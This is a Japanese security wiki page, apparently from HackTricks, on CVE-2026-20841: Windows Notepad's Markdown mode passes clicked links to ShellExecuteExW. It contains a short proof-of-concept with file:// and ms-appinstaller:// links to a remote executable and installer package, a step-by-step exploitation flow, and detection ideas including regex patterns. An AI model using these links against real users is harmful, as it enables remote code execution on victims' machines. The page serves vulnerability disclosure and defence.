# <span class="translation-source-anchor" id="windows-protocol-handler--shellexecute-abuse-markdown-renderers"></span>Windowsプロトコルハンドラー / ShellExecuteの悪用（Markdownレンダラー）

{{#include ../banners/hacktricks-training.md}}

MarkdownまたはHTMLを表示するWindowsアプリケーションは、クリックされたリンク先を`ShellExecuteExW`に渡すことがあります。ShellExecuteは登録済みのURIスキームやファイルの関連付けに従って処理を振り分けるため、レンダラーはすべてのリンクがHTTP(S)だと想定せず、明示的な許可リストを用意する必要があります。以下のNotepadの動作はCVE-2026-20841について説明したものであり、すべてのレンダラーに一般化すべきではありません。<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="shellexecuteexw-surface-in-windows-notepad-markdown-mode"></span>Windows NotepadのMarkdownモードにおけるShellExecuteExWの攻撃対象領域
- Notepadは、`sub_1400ED5D0()`内の固定文字列比較により、**`.md`拡張子の場合に限って** Markdownモードを選択します。<sup>[[1]](#references)</sup>
- サポートされるMarkdownリンク：
  - 標準形式：`[text](target)`
  - オートリンク：`<target>`（`[target](target)`として表示）。そのため、ペイロードと検出の両方で、どちらの構文も考慮する必要があります。
- リンクのクリックは`sub_140170F60()`で処理されます。この関数は脆弱なフィルタリングを行った後、`ShellExecuteExW`を呼び出します。
- `ShellExecuteExW`は、HTTP(S)だけでなく、**設定されている任意のプロトコルハンドラー**に処理を振り分けます。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="payload-considerations"></span>ペイロードに関する考慮事項
- リンク内の`\\`シーケンスは、`ShellExecuteExW`に渡される前に **`\`に正規化される**ため、UNCやパスの作成および検出に影響します。
- `.md`ファイルは**既定ではNotepadに関連付けられていません**。被害者がファイルをNotepadで開き、リンクをクリックする必要がありますが、表示後はリンクをクリックできます。
- 危険なスキームの例：<sup>[[1]](#references)</sup>
  - `file://`：ローカルまたはUNCのペイロードを起動します。
  - `ms-appinstaller://`：App Installerの処理を開始します。ほかにも、ローカルに登録されたスキームが悪用される可能性があります。

### <span class="translation-source-anchor" id="minimal-poc-markdown"></span>最小限のPoC用Markdown
```markdown
[run](file://\\192.0.2.10\\share\\evil.exe)
<ms-appinstaller://\\192.0.2.10\\share\\pkg.appinstaller>
```

### <span class="translation-source-anchor" id="exploitation-flow"></span>悪用の流れ
1. NotepadがMarkdownとして表示するよう、**`.md`ファイル**を作成します。
2. 危険なURIスキーム（`file:`、`ms-appinstaller:`、またはインストール済みの任意のハンドラー）を使ったリンクを埋め込みます。
3. ファイルを（HTTP/HTTPS/FTP/IMAP/NFS/POP3/SMTP/SMBなどで）配布し、ユーザーにNotepadで開かせます。
4. クリックすると、**正規化されたリンク**が`ShellExecuteExW`に渡され、対応するプロトコルハンドラーがユーザーのコンテキストで参照先のコンテンツを実行します。<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="detection-ideas"></span>検出のアイデア
- ドキュメントの転送によく使われるポート／プロトコル経由での`.md`ファイルの転送を監視します：`20/21 (FTP)`、`80 (HTTP)`、`443 (HTTPS)`、`110 (POP3)`、`143 (IMAP)`、`25/587 (SMTP)`、`139/445 (SMB/CIFS)`、`2049 (NFS)`、`111 (portmap)`。
- Markdownリンク（標準形式と自動リンク）を解析し、**大文字と小文字を区別せず** `file:`または`ms-appinstaller:`を検索します。
- リモートリソースへのアクセスを検出する、ベンダー提供の正規表現：
```
(\x3C|\[[^\x5d]+\]\()file:(\x2f|\x5c\x5c){4}
(\x3C|\[[^\x5d]+\]\()ms-appinstaller:(\x2f|\x5c\x5c){2}
```
- ZDIが説明するベンダーの修正では、許可される対象をローカルファイルとHTTP(S)に制限しています。登録されている攻撃対象領域はシステムごとに異なるため、必要に応じて、ほかのインストール済みプロトコルハンドラーも検出対象に追加してください。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料
- [1] [CVE-2026-20841：Windows Notepadにおける任意コード実行](https://www.thezdi.com/blog/2026/2/19/cve-2026-20841-arbitrary-code-execution-in-the-windows-notepad)
- [2] [CVE-2026-20841のPoC](https://github.com/BTtea/CVE-2026-20841-PoC)
- [3] [Microsoft Learn — `ShellExecuteExW`](https://learn.microsoft.com/en-us/windows/win32/api/shellapi/nf-shellapi-shellexecuteexw)

{{#include ../banners/hacktricks-training.md}}
